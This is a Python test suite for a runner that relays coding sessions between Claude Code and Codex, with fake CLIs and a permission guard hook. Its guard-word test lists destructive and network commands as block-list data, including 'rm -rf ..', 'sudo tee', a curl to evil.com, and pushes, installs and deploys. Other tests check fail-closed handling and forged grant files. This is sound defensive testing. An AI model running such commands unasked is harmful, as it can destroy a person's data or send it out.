#!/usr/bin/env python3
"""Offline tests for baton_run.py and relay_guard.py — fake `claude`/`codex` on PATH play a scripted plan, so no
model is called and nothing costs money. The fake claude runs the PreToolUse hook from the --settings file the way
Claude Code would, so the guard wiring is tested too.  python3 -m unittest -v relay/test_baton_run.py   (from the repository root)"""
import builtins, contextlib, io, json, os, shlex, shutil, signal, subprocess, sys, tempfile, time, unittest

H = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, H)
import baton_run, relay_guard
relay_guard.LANG = "ko"  # the tests below read the Korean texts; TestEnglish switches per test (P12)

ROOT = os.path.expanduser("~/.cache/baton/test-relay")  # not under a temp folder: the guard lets writes and deletes there through

FAKE_CLAUDE = r'''#!/usr/bin/env python3
import json, os, subprocess, sys, uuid
argv = sys.argv[1:]
plan_f = os.environ["FAKE_PLAN"]
plan = json.load(open(plan_f))
pos = int(open(plan_f + ".pos").read()) if os.path.exists(plan_f + ".pos") else 0
open(plan_f + ".pos", "w").write(str(pos + 1))
with open(plan_f + ".calls", "a") as f:
    f.write(json.dumps({"agent": "claude", "argv": argv, "shadow_env": os.environ.get("BATON_RELAY_SHADOW"),
                        "nudge": os.environ.get("BATON_HANDOFF_NUDGE")}) + "\n")
def fail(msg):
    open(plan_f + ".error", "a").write(msg + "\n"); sys.exit(3)
if pos >= len(plan): fail(f"claude call {pos} past the plan")
step = plan[pos]
prompt = argv[argv.index("-p") + 1]
if step.get("agent", "claude") != "claude": fail(f"step {pos}: wanted {step.get('agent')}, got claude")
if step.get("expect") and not prompt.startswith(step["expect"]) and step["expect"] not in prompt:
    fail(f"step {pos}: prompt {prompt[:80]!r} lacks {step['expect']!r}")
if step.get("crash"):  # any other result-less failure (a resume the CLI refuses for another reason)
    sys.stderr.write("Error: could not resume\n"); sys.exit(1)
if step.get("lost"):  # the CLI lost the session it was asked to resume: no stream, an error, exit 1
    sys.stderr.write("No conversation found with session ID: " + (argv[argv.index("--resume") + 1] if "--resume" in argv else "-") + "\n")
    sys.exit(1)
session =argv[argv.index("--resume") + 1] if "--resume" in argv else str(uuid.uuid4())
settings = json.load(open(argv[argv.index("--settings") + 1]))
guard = settings["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
cost_f = f"{plan_f}.{session}.cost"
total = (float(open(cost_f).read()) if os.path.exists(cost_f) else 0.0) + step.get("cost", 0.1)
open(cost_f, "w").write(str(total))
def out(d): print(json.dumps(d, ensure_ascii=False), flush=True)
def usage(n): return {"input_tokens": 1, "cache_creation_input_tokens": 0, "cache_read_input_tokens": n - 1}
out(dict({"type": "system", "subtype": "init", "session_id": session, "permissionMode": "auto"}, **step.get("init", {})))
if step.get("rate"):  # the CLI sends these before and between messages; the runner keeps the last one
    out({"type": "rate_limit_event", "rate_limit_info": {"status": "allowed_warning", "unifiedWindows": step["rate"]}})
denials, first = [], True
for call in step.get("tools", []):
    tool, inp = call["tool"], dict(call["input"])
    if "file_path" in inp and not os.path.isabs(inp["file_path"]):
        inp["file_path"] = os.path.join(os.getcwd(), inp["file_path"])
    out({"type": "assistant", "message": {"id": str(uuid.uuid4()), "content": [{"type": "tool_use", "name": tool, "input": inp}],
                                          "usage": usage(step.get("ctx0", step["ctx"]) if first else step["ctx"])}})
    first = False
    r = subprocess.run(guard, shell=True, capture_output=True, text=True,
                       input=json.dumps({"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": inp, "cwd": os.getcwd()}))
    dec = (json.loads(r.stdout).get("hookSpecificOutput") or {}).get("permissionDecision") if r.stdout.strip() else None
    if dec == "deny":
        denials.append({"tool_name": tool, "tool_use_id": "t", "tool_input": inp})
        continue
    if tool == "Write":
        os.makedirs(os.path.dirname(inp["file_path"]), exist_ok=True)
        open(inp["file_path"], "w").write(inp["content"])
    elif tool == "Bash":
        subprocess.run(inp["command"], shell=True, capture_output=True)
out({"type": "assistant", "message": {"id": str(uuid.uuid4()), "content": [{"type": "text", "text": step.get("text", "ok")}],
                                      "usage": usage(step.get("ctx0", step["ctx"]) if first else step["ctx"])}})
if step.get("api_error"):
    out({"type": "result", "subtype": "success", "is_error": True, "result": "API Error: 529 overloaded", "session_id": session,
         "total_cost_usd": total, "permission_denials": []})
    sys.exit(1)
if step.get("limited"):
    out({"type": "result", "subtype": "success", "is_error": True, "result": "Claude usage limit reached", "session_id": session,
         "total_cost_usd": total, "permission_denials": []})
    sys.exit(1)
out({"type": "result", "subtype": "success", "is_error": False, "result": step.get("text", "ok"), "session_id": session,
     "total_cost_usd": total, "permission_denials": denials})
'''

FAKE_CODEX = r'''#!/usr/bin/env python3
import json, os, sys, uuid
argv = sys.argv[1:]
plan_f = os.environ["FAKE_PLAN"]
plan = json.load(open(plan_f))
pos = int(open(plan_f + ".pos").read()) if os.path.exists(plan_f + ".pos") else 0
open(plan_f + ".pos", "w").write(str(pos + 1))
with open(plan_f + ".calls", "a") as f:
    f.write(json.dumps({"agent": "codex", "argv": argv, "codex_home": os.environ.get("CODEX_HOME")}) + "\n")
step = plan[pos]
if step.get("agent") != "codex" or (step.get("expect") and step["expect"] not in argv[-1]):
    open(plan_f + ".error", "a").write(f"step {pos}: codex got {argv[-1][:80]!r}\n"); sys.exit(3)
if step.get("fail"):
    sys.stderr.write("Error: thread could not be resumed\n"); sys.exit(1)
def out(d): print(json.dumps(d, ensure_ascii=False), flush=True)
out({"type": "thread.started", "thread_id": argv[argv.index("resume") + 1] if "resume" in argv else str(uuid.uuid4())})
for p, c in (step.get("writes") or {}).items():
    open(p, "w").write(c)
    out({"type": "item.completed", "item": {"type": "file_change", "changes": [{"kind": "update", "path": p}]}})
out({"type": "item.completed", "item": {"type": "agent_message", "text": step.get("text", "ok")}})
out({"type": "turn.completed", "usage": {"input_tokens": 1000, "output_tokens": 10}})
'''

CHECKER = '''import sys
t = open(sys.argv[1]).read()
sys.exit(0 if "## 목표" in t else (print("빠진 절: 목표") or 1))
'''

HANDOFF_OK = "# Session Handoff\n\n## 목표\n- 시험\n"


def git(repo, *a):
    return subprocess.run(["git", "-C", repo, *a], capture_output=True, text=True, check=True).stdout.strip()


def wr(path, text, mode="w"):
    with open(path, mode) as f:
        f.write(text)


def rd(path):
    with open(path) as f:
        return f.read()


class Base(unittest.TestCase):
    def setUp(self):
        os.makedirs(ROOT, exist_ok=True)
        self.tmp = tempfile.mkdtemp(dir=ROOT)
        self.bin, self.stage, self.repo = f"{self.tmp}/bin", f"{self.tmp}/stage", f"{self.tmp}/repo"
        os.makedirs(self.bin)
        os.makedirs(f"{self.stage}/lib")
        wr(f"{self.stage}/lib/handoff_check.py", CHECKER)
        for name, src in (("claude", FAKE_CLAUDE), ("codex", FAKE_CODEX)):
            wr(f"{self.bin}/{name}", src)
            os.chmod(f"{self.bin}/{name}", 0o755)
        os.makedirs(self.repo)
        git(self.repo, "init", "-q", "-b", "main")
        git(self.repo, "config", "user.name", "t")
        git(self.repo, "config", "user.email", "t@example.invalid")
        for f in ("notes.txt", "old.txt", "staged.txt"):
            wr(f"{self.repo}/{f}", f + "\n")
        git(self.repo, "add", ".")
        git(self.repo, "commit", "-q", "-m", "init")
        self.main_sha = git(self.repo, "rev-parse", "HEAD")
        self.plan = f"{self.tmp}/plan.json"
        self.env = mock_env(PATH=f"{self.bin}:{os.environ['PATH']}", FAKE_PLAN=self.plan, BATON_LANG=getattr(self, "LANG", "ko"))
        self.env.__enter__()
        self.codex_home, self.user_settings = baton_run.CODEX_HOME, baton_run.USER_SETTINGS
        baton_run.CODEX_HOME = f"{self.tmp}/codex-home"
        baton_run.USER_SETTINGS = f"{self.tmp}/user-settings.json"  # never the real ~/.claude/settings.json

    def tearDown(self):
        self.env.__exit__(None, None, None)
        baton_run.CODEX_HOME, baton_run.USER_SETTINGS = self.codex_home, self.user_settings
        err = f"{self.plan}.error"
        msg = rd(err) if os.path.exists(err) else ""
        shutil.rmtree(self.tmp, ignore_errors=True)
        self.assertEqual(msg, "", "fake agent saw an unexpected call")

    def set_plan(self, steps):
        wr(self.plan, json.dumps(steps, ensure_ascii=False))

    def calls(self):
        return [json.loads(x) for x in rd(f"{self.plan}.calls").splitlines()] if os.path.exists(f"{self.plan}.calls") else []

    def engine(self, **kw):
        kw.setdefault("grow", 100)
        return baton_run.Engine(kw.pop("repo", self.repo), self.stage, **kw)

    def committed(self, rev="HEAD"):
        return set(git(self.repo, "-c", "core.quotepath=false", "show", "--no-renames", "--name-only", "--format=", rev).splitlines())

    def state(self):
        return json.loads(rd(f"{self.repo}/.baton/relay-state.json"))

    def task(self, text):
        wr(f"{self.tmp}/task.md", text)
        return f"{self.tmp}/task.md"

    def run_main(self, *args):
        with quiet() as out:
            rc = baton_run.main([*args, "--stage", self.stage])
        return rc, out.getvalue()


@contextlib.contextmanager
def mock_env(**kv):
    old = {k: os.environ.get(k) for k in kv}
    os.environ.update(kv)
    try:
        yield
    finally:
        for k, v in old.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v


@contextlib.contextmanager
def answers(*xs):
    it, real = iter(xs), builtins.input
    builtins.input = lambda prompt="": next(it)
    try:
        yield
    finally:
        builtins.input = real


def quiet():
    return contextlib.redirect_stdout(io.StringIO())


HANDOFF_STEP = dict(expect="인계서 써 줘", ctx=1300, tools=[dict(tool="Write", input=dict(file_path="HANDOFF.md", content=HANDOFF_OK))])


class CommitScope(Base):
    def test_switch_commits_only_what_changed_on_a_work_branch(self):
        wr(f"{self.repo}/notes.txt", "person's edit\n", "a")  # the person's uncommitted work
        wr(f"{self.repo}/scratch.txt", "person's untracked file\n")
        wr(f"{self.repo}/staged.txt", "staged by the person\n", "a")
        git(self.repo, "add", "staged.txt")
        self.set_plan([
            dict(ctx0=1000, ctx=1200, tools=[  # 1200 > 1000 + grow 100 -> rule A
                dict(tool="Write", input=dict(file_path="app.py", content="print(1)\n")),
                dict(tool="Bash", input=dict(command="mkdir -p .omc/state && echo {} > .omc/state/s.json")),
                dict(tool="Bash", input=dict(command="git rm -q old.txt")),
            ]),
            HANDOFF_STEP,
            dict(expect="이어서 — ", ctx0=900, ctx=950),
        ])
        e = self.engine()
        self.assertTrue(e.state()["branch"].startswith("baton/"))
        self.assertEqual(e.state()["base_branch"], "main")
        n = e.maybe_switch(e.send("일해"))
        self.assertIn("새 세션", n)
        self.assertEqual(git(self.repo, "rev-parse", "main"), self.main_sha, "the person's branch must not move")
        self.assertEqual(git(self.repo, "symbolic-ref", "--short", "HEAD"), e.state()["branch"])
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md", "old.txt"})
        self.assertEqual(git(self.repo, "diff", "--cached", "--name-only"), "staged.txt", "the person's staged change stays staged")
        left = git(self.repo, "-c", "core.quotepath=false", "status", "--porcelain", "--untracked-files=all")
        for p in ("notes.txt", "scratch.txt", "staged.txt", ".omc/state/s.json"):
            self.assertIn(p, left)
        e.send("다음")
        self.assertNotIn("--resume", self.calls()[-1]["argv"], "a fresh segment starts a fresh session")
        self.assertEqual(e.seg()["base_ctx"], 900)

    def test_a_file_the_person_had_changed_counts_once_the_agent_changes_it(self):
        wr(f"{self.repo}/notes.txt", "person's edit\n", "a")
        self.set_plan([
            dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="notes.txt", content="agent rewrote\n"))]),
            HANDOFF_STEP,
        ])
        e = self.engine()
        n = e.maybe_switch(e.send("일해"))
        self.assertEqual(self.committed(), {"notes.txt", "HANDOFF.md"})
        self.assertEqual(e.state()["segments"][0]["mixed"], ["notes.txt"])
        self.assertIn("실행 전에 고쳐 둔 파일 1개도 담김: notes.txt", n)

    def test_hard_paths_literal_globs_worktree_rename_staged_then_deleted(self):
        for f in ("a[12].txt", "a1.txt", "mv_me.txt"):
            wr(f"{self.repo}/{f}", f + "\n")
        git(self.repo, "add", ".")
        git(self.repo, "commit", "-q", "-m", "more")
        wr(f"{self.repo}/a1.txt", "person's edit\n", "a")  # a glob `a[12].txt` must not take this
        wr(f"{self.repo}/staged_new.txt", "staged by the person\n")
        git(self.repo, "add", "staged_new.txt")
        self.set_plan([
            dict(ctx0=1000, ctx=1200, tools=[
                dict(tool="Bash", input=dict(command="echo agent >> 'a[12].txt'")),
                dict(tool="Bash", input=dict(command="mv mv_me.txt moved.txt && git add -N moved.txt")),  # worktree-only rename
                dict(tool="Bash", input=dict(command="rm staged_new.txt")),  # staged-added, then deleted (AD)
            ]),
            HANDOFF_STEP,
        ])
        e = self.engine()
        e.maybe_switch(e.send("일해"))
        self.assertEqual(self.committed(), {"a[12].txt", "moved.txt", "mv_me.txt", "HANDOFF.md"})
        self.assertIn("a1.txt", git(self.repo, "-c", "core.quotepath=false", "status", "--porcelain"), "the person's edit stays uncommitted")

    def test_runner_commits_skip_the_repos_commit_hooks(self):
        wr(f"{self.repo}/.git/hooks/commit-msg", "#!/bin/sh\nexit 1\n")
        os.chmod(f"{self.repo}/.git/hooks/commit-msg", 0o755)
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n"))]), HANDOFF_STEP])
        e = self.engine()
        e.maybe_switch(e.send("일해"))
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md"})

    def test_started_in_a_subfolder(self):
        os.makedirs(f"{self.repo}/src")
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="src/b.py", content="x\n"))]), HANDOFF_STEP])
        e = self.engine(repo=f"{self.repo}/src")
        self.assertEqual(e.repo, os.path.realpath(self.repo))
        e.maybe_switch(e.send("일해"))
        self.assertEqual(self.committed(), {"src/b.py", "HANDOFF.md"})

    def test_restart_on_the_work_branch_keeps_the_original_base(self):
        self.set_plan([dict(ctx0=1000, ctx=1000)])
        e = self.engine()
        e.send("일해")
        branch = e.state()["branch"]
        e2 = self.engine()
        self.assertEqual((e2.state()["branch"], e2.state()["base_branch"]), (branch, "main"))
        os.remove(e2.path)
        self.assertEqual(self.engine().state()["base_branch"], "(unknown)", "never 'merge baton/X into baton/X'")

    def test_linked_worktree_commits_and_not_a_repo(self):
        wt = f"{self.tmp}/wt"
        git(self.repo, "worktree", "add", "-q", wt, "-b", "side")
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="w.py", content="x\n"))]), HANDOFF_STEP])
        e = self.engine(repo=wt)  # .git is a file there
        e.maybe_switch(e.send("일해"))
        self.assertEqual(set(git(wt, "show", "--no-renames", "--name-only", "--format=", "HEAD").splitlines()), {"w.py", "HANDOFF.md"})
        self.assertIn(".baton/", rd(git(wt, "rev-parse", "--path-format=absolute", "--git-path", "info/exclude")))
        plain = f"{self.tmp}/plain"
        os.makedirs(plain)
        with self.assertRaises(baton_run.Stop):
            baton_run.Engine(plain, self.stage)


class Threshold(Base):
    def test_limit_is_segment_start_plus_grow(self):
        self.set_plan([dict(ctx0=58000, ctx=70000), dict(ctx=79000), HANDOFF_STEP])
        e = self.engine(grow=20000)
        self.assertIsNone(e.maybe_switch(e.send("하나")))
        self.assertEqual(e.limit(), 78000)
        self.assertIn("맥락 79K > 78K", e.maybe_switch(e.send("둘")))

    def test_fixed_threshold_overrides(self):
        self.set_plan([])
        self.assertEqual(self.engine(threshold=60000).limit(), 60000)


class Budget(Base):
    def test_chat_keeps_the_handoff_reserve_when_money_runs_out(self):
        self.set_plan([dict(expect="하나", ctx=1000, cost=0.2), dict(HANDOFF_STEP, cost=0.2)])
        with answers("하나", "둘", "/exit"), quiet() as out:
            rc = baton_run.main(["chat", "--repo", self.repo, "--stage", self.stage, "--budget", "1.6", "--call-cap", "0.5"])
        st = self.state()
        self.assertIn("예산이 다 됐습니다", out.getvalue())
        self.assertEqual((rc, st["status"], len(self.calls())), (0, "done", 2), "message 2 never called; /exit still wrote the handoff")
        self.assertIn("HANDOFF.md", self.committed())

    def test_ctrl_c_charges_one_call_and_keeps_the_opener(self):
        self.set_plan([])
        e = self.engine(call_cap=1.5)
        s = e.seg()
        s.update(session="S", session_cost=3.0)
        real = baton_run.stream

        def interrupted(cmd, cwd, log, environ, on_line, timeout=1800):
            raise KeyboardInterrupt
        baton_run.stream = interrupted
        try:
            with self.assertRaises(KeyboardInterrupt):
                e.send("하나")
            self.assertEqual((e.st["totals"]["claude_usd"], s["session_cost"]), (1.5, 4.5), "not parent + cap")
            e._new_segment("claude")  # a fresh segment: the opener belongs to its first real message
            with self.assertRaises(KeyboardInterrupt):
                e.send("둘")
            self.assertTrue(e.seg()["opener"], "no session started, so the opener is not used up")
            self.assertTrue(e.seg()["chunks"][-1]["interrupted"])
        finally:
            baton_run.stream = real


class Approvals(Base):
    def test_chat_asks_grants_once_and_the_grant_is_used_up(self):
        cmd = "curl --version"
        self.set_plan([
            dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command=cmd))]),
            dict(expect="사용자가 승인했다", ctx=1000, tools=[dict(tool="Bash", input=dict(command=cmd))]),
            dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command=cmd))]),
        ])
        e = self.engine(grow=10 ** 6)
        with answers("y"), quiet():
            t = baton_run.turn_loop(e, "버전 봐", True, lambda e, t: None)
        self.assertEqual(t["approvals"], [], "after the grant the call went through")
        second = self.calls()[1]["argv"]
        allowed = second[second.index("--allowedTools") + 1]
        self.assertIn(f"Bash({cmd})", allowed)
        self.assertIn(f"Bash(rtk {cmd})", allowed, "the RTK-rewritten form is allowed too")
        self.assertEqual(json.loads(rd(e.grants_path))["once"], [], "a once-grant is used up by one call")
        self.assertEqual([x["granted"] for x in e.state()["approvals"]], ["once"])
        self.assertEqual(len(e.pending(e.send("또"))), 1, "the same command is blocked again")
        self.assertEqual(e.state()["approvals"][0]["source"], "guard", "guard and Claude's own denial are one item")

    def test_refused_and_always(self):
        self.set_plan([
            dict(ctx=1000, tools=[dict(tool="mcp__claude_ai_Gmail__send_message", input={})]),
            dict(ctx=1000, tools=[dict(tool="WebSearch", input=dict(query="x"))]),
            dict(expect="사용자가 승인했다", ctx=1000),
            dict(ctx=1000, tools=[dict(tool="WebSearch", input=dict(query="y"))]),
        ])
        e = self.engine(grow=10 ** 6)
        with answers("n"), quiet():
            baton_run.turn_loop(e, "메일 보내", True, lambda e, t: None)
        self.assertEqual(e.state()["approvals"][-1]["granted"], False)
        with answers("a"), quiet():
            baton_run.turn_loop(e, "검색해", True, lambda e, t: None)
        self.assertEqual(e.pending(e.send("또 검색")), [], "an always-grant lasts the run")

    def test_sweeping_git_add_is_turned_back_without_asking(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="git add -A && git commit -qm x"))])])
        wr(f"{self.repo}/notes.txt", "person's edit\n", "a")
        e = self.engine(grow=10 ** 6)
        t = e.send("커밋해")
        self.assertEqual(e.pending(t), [], "nobody is asked")
        self.assertEqual(git(self.repo, "rev-parse", "HEAD"), self.main_sha, "the sweep did not run")

    def test_run_mode_stops_for_a_person_and_commits_the_work(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n")),
                                             dict(tool="Bash", input=dict(command="git push origin main"))]), HANDOFF_STEP])
        rc, _ = self.run_main("run", "--repo", self.repo, "--task", self.task("올려 줘"), "--grow", "100000")
        st = self.state()
        self.assertEqual(rc, 1)
        self.assertTrue(st["status"].startswith("stopped: approval needed") and st["status"].endswith("(handoff written)"), st["status"])
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md"}, "the work and the handoff (v0.5: the next run starts fresh)")

    def test_run_mode_done_with_a_pending_approval_still_finishes(self):
        self.set_plan([dict(ctx=1000, text="다 했다\nRELAY: DONE", tools=[dict(tool="Bash", input=dict(command="git push origin HEAD"))]),
                       HANDOFF_STEP])
        rc, _ = self.run_main("run", "--repo", self.repo, "--task", self.task("하고 올려"), "--grow", "100000")
        st = self.state()
        self.assertEqual((rc, st["status"]), (0, "done"))
        self.assertEqual([x["granted"] for x in st["approvals"]], [None], "recorded as waiting for the person")

    def test_relay_done_counts_only_on_the_last_line(self):
        t = dict(limited=False, text="RELAY: DONE 라고 쓰라고 했지만 아직이다\nRELAY: NEXT 3단계")
        self.assertFalse(baton_run.is_done(t))
        self.assertTrue(baton_run.is_done(dict(t, text="끝\n`RELAY: DONE`")))

    def test_guard_as_a_hook(self):
        d = f"{self.repo}/.baton"
        os.makedirs(d, exist_ok=True)
        ev = json.dumps(dict(tool_name="Bash", tool_input=dict(command="rtk git push origin main")))
        run = lambda **kv: subprocess.run([sys.executable, relay_guard.__file__], input=ev, capture_output=True, text=True,
                                          env=dict({k: v for k, v in os.environ.items() if k != "BATON_RELAY_DIR"}, **kv)).stdout
        self.assertEqual(run(), "", "no BATON_RELAY_DIR: never touches an ordinary session")
        out = json.loads(run(BATON_RELAY_DIR=d))["hookSpecificOutput"]
        self.assertEqual(out["permissionDecision"], "deny")
        self.assertEqual(json.loads(rd(f"{d}/relay-denials.jsonl").splitlines()[0])["key"], "Bash:git push origin main")
        wr(f"{d}/relay-grants.json", json.dumps({"once": ["Bash:git push origin main"], "always": ["Bash:git push origin main"]}))
        self.assertIn("deny", run(BATON_RELAY_DIR=d), "a grants FILE grants nothing: a Bash glob could have written it (review 11-28)")
        self.assertEqual(run(BATON_RELAY_DIR=d, BATON_RELAY_GRANTS=json.dumps(["Bash:git push origin main"])), "",
                         "the runner's grant (env) for the plain form covers the rtk form")
        self.assertIn("deny", run(BATON_RELAY_DIR=d, BATON_RELAY_GRANTS="{broken"), "unreadable grants: nothing is granted")
        out = json.loads(run(BATON_RELAY_DIR=f"{self.tmp}/missing/.baton") or "{}").get("hookSpecificOutput") or {}
        wr(f"{d}/relay-grants.json", "{}")
        self.assertEqual(out.get("permissionDecision"), "deny", "an internal error denies (fail closed)")

    def test_guard_words(self):
        block = ["git push origin main", "rtk git push", "git status && git push", 'bash -c "git push -f"', "echo $(curl -s x.com)",
                 "FOO=1 curl x.com", "timeout 5 ssh host", "rm -rf src", "rm -rf ..", "pip install requests", "python3 -m pip install x",
                 "npm install", "git reset --hard HEAD", "git reset --merge", "git rm -rf src", "git rm -qf a.py", "git rm --force a.py", "git -C /x push", "git checkout -- a.py", "cat x | sudo tee y",
                 'eval "git push"', "git branch -D old", "/usr/bin/curl x.com", "open https://x", "npx foo", "git stash drop",
                 # review 11-27: second lines, keywords, combined flags, git network, publish/deploy/download, find
                 "git add x\ngit commit -m x\ngit push origin HEAD", "python3 -m pytest -q\ngh pr create --fill", "git \\\n push origin main",
                 "if ! git diff --quiet; then git push; fi", "for f in a b; do curl https://x.com/$f; done", 'bash -lc "git push"',
                 "sh -ec 'curl x.com'", "git pull", "git fetch origin", "git clone https://x", "git submodule update --init",
                 "python3 -m twine upload dist/*", "gem push x.gem", "hatch publish", "vercel deploy", "aws s3 cp a s3://b", "uvx ruff",
                 "pnpm dlx foo", "npm exec foo", "yarn", "bundle install", "go mod tidy", "brew upgrade", "find . -name x -delete",
                 "find . -exec rm -rf {} +", "env -u HOME curl x.com", "timeout -s KILL 5 curl x.com", "git --git-dir .git push",
                 "curl localhost:3000 https://evil.com"]
        allow = ['git commit -m "docs: explain git push and curl"', "python3 -m unittest discover -s tests", "git add a.py && git commit -m x",
                 "rm a.txt", "npm test", "git reset HEAD a", "git rm -rq src", "git rm -rf --cached src", "git rm --dry-run -f a", "git log --oneline | head", 'grep -n "curl" a.sh', 'echo "unbalanced',
                 "git branch --show-current", "git stash", "git diff HEAD~1", "rm -rf build dist", "rm -f a.pyc", "rm -rf /tmp/x",
                 "curl localhost:3000", "curl -s http://127.0.0.1:8000/health", "command -v gh", "git restore --staged a.py", "git clean -n",
                 "git commit -m \"$(cat <<'EOF'\nfiles that don't open cleanly; curl later\nEOF\n)\"", "cat > x.md <<'EOF'\ndon't open\ngit push\nEOF",
                 "python3 -m http.server 8000", "bash run.sh", "uv run pytest"]
        sweep = ["git add -A", "git add .", "git add -u", "git commit -am x", "git add --all && git commit -m x"]
        self.assertEqual([c for c in block if relay_guard.why_blocked("Bash", {"command": c}, "/r") in (None, relay_guard.SWEEP)], [])
        self.assertEqual([c for c in allow if relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])
        self.assertEqual([c for c in sweep if relay_guard.why_blocked("Bash", {"command": c}, "/r") != relay_guard.SWEEP], [])
        os.makedirs(f"{self.repo}/node_modules/.bin")
        wr(f"{self.repo}/node_modules/.bin/tsc", "")
        self.assertIsNone(relay_guard.why_blocked("Bash", {"command": "npx tsc --noEmit"}, self.repo), "a tool already in the repo")
        self.assertTrue(relay_guard.why_blocked("Write", {"file_path": "/etc/hosts"}, "/r"))
        self.assertTrue(relay_guard.why_blocked("Edit", {"file_path": "/r/.git/config"}, "/r"))
        self.assertIsNone(relay_guard.why_blocked("Write", {"file_path": "/r/src/a.py"}, "/r"))
        self.assertIsNone(relay_guard.why_blocked("Read", {"file_path": "/etc/hosts"}, "/r"))


class Relay(Base):
    def test_run_with_simulated_limit_goes_to_codex_and_back(self):
        wr(f"{self.repo}/HANDOFF.md", HANDOFF_OK + "- 실행 전부터 있던 인계서\n")  # dirty before the run: not a sign codex wrote it
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계 끝\nRELAY: NEXT 2단계"),
            dict(expect="인계서 써 줘", ctx=1100, tools=[dict(tool="Write", input=dict(file_path="HANDOFF.md", content=HANDOFF_OK))]),
            dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", writes={"b.py": "x = 2\n"}, text="2단계 끝\nRELAY: NEXT 3단계"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="이어서 — 계속해서", ctx=1000, text="다 했다\nRELAY: DONE"),
            dict(expect="인계서 써 줘", ctx=1100, tools=[dict(tool="Write", input=dict(file_path="HANDOFF.md", content=HANDOFF_OK + "- 끝\n"))]),
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100000", "--simulate-limit-after", "1")
        st = self.state()
        self.assertEqual((rc, st["status"], st["totals"]["switches"]), (0, "done", 2), out)
        self.assertEqual([s["switch"] for s in st["segments"]], ["simulated-limit", "back", "done"])
        self.assertEqual(st["segments"][1]["handoff"], "written by codex on request", "codex was asked: it had not touched HANDOFF.md")
        self.assertIn("b.py", st["segments"][1]["committed"])
        self.assertEqual(self.calls()[2]["codex_home"], baton_run.CODEX_HOME, "codex never runs on ~/.codex")
        self.assertIn("git 커밋은 하지 않는다", self.calls()[0]["argv"][self.calls()[0]["argv"].index("-p") + 1])

    def test_real_limit_in_chat_goes_to_codex_and_stays(self):
        self.set_plan([
            dict(ctx=1000, limited=True),  # no HANDOFF.md yet and no handoff request to a limited Claude
            dict(agent="codex", expect="같은 부탁", text="했다", writes={"c.py": "x\n"}),
            dict(agent="codex", expect="둘째 부탁", text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6)  # chat's default codex_turns=1
        with quiet():
            t = baton_run.turn_loop(e, "같은 부탁", True, lambda e, t: None)
            self.assertEqual((e.seg()["agent"], t["text"]), ("codex", "했다"))
            t = baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        self.assertEqual((e.seg()["agent"], len(e.state()["segments"]), t["text"]), ("codex", 2, "또 했다"), "no flip back to a limited Claude")
        first = e.state()["segments"][0]
        self.assertIn("could not write", first["handoff"])
        self.assertTrue(first["check"]["carried"], "a failed check with a limited agent goes on")
        self.assertIn("resume", self.calls()[2]["argv"], "the second message continues the same Codex thread")


class Chat(Base):
    def test_chat_end_to_end(self):
        self.set_plan([dict(expect="안녕", ctx=1000, text="안녕하세요"), HANDOFF_STEP])
        with answers("안녕", "/status", "/exit"), quiet() as out:
            rc = baton_run.main(["chat", "--repo", self.repo, "--stage", self.stage])
        st = self.state()
        self.assertEqual((rc, st["status"]), (0, "done"))
        self.assertIn("안녕하세요", out.getvalue())
        self.assertIn("✓ 끝", out.getvalue())
        self.assertIn("HANDOFF.md", self.committed())
        self.assertEqual(git(self.repo, "rev-parse", "main"), self.main_sha)

    def test_exit_without_work_writes_no_handoff(self):
        self.set_plan([])
        with answers("/exit"), quiet():
            rc = baton_run.main(["chat", "--repo", self.repo, "--stage", self.stage])
        self.assertEqual((rc, self.calls()), (0, []))


class Review2(Base):
    """Re-review 11-27: findings that must stay fixed."""

    def test_no_commit_when_head_left_the_work_branch(self):
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n"))]), HANDOFF_STEP])
        e = self.engine()
        t = e.send("일해")
        git(self.repo, "switch", "-q", "main")  # the person, in another terminal
        with self.assertRaises(baton_run.Stop) as cm:
            e.maybe_switch(t)
        self.assertIn("HEAD left the work branch", str(cm.exception))
        self.assertEqual(git(self.repo, "rev-parse", "main"), self.main_sha, "nothing landed on main")

    def test_prepare_commit_msg_hook_does_not_block_checkpoints(self):
        for h in ("prepare-commit-msg", "post-checkout"):
            wr(f"{self.repo}/.git/hooks/{h}", "#!/bin/sh\nexit 1\n")
            os.chmod(f"{self.repo}/.git/hooks/{h}", 0o755)
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n"))]), HANDOFF_STEP])
        e = self.engine()
        e.maybe_switch(e.send("일해"))
        self.assertEqual(self.committed(), {"app.py", "HANDOFF.md"})

    def test_run_out_of_budget_still_writes_the_handoff(self):
        self.set_plan([dict(ctx=1000, cost=0.2, text="1단계\nRELAY: NEXT 2"), dict(HANDOFF_STEP, cost=0.2)])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("길게"), "--grow", "100000",
                                "--budget", "1.6", "--call-cap", "0.5")
        st = self.state()
        self.assertIn("handoff written", st["status"], out)
        self.assertIn("HANDOFF.md", self.committed())

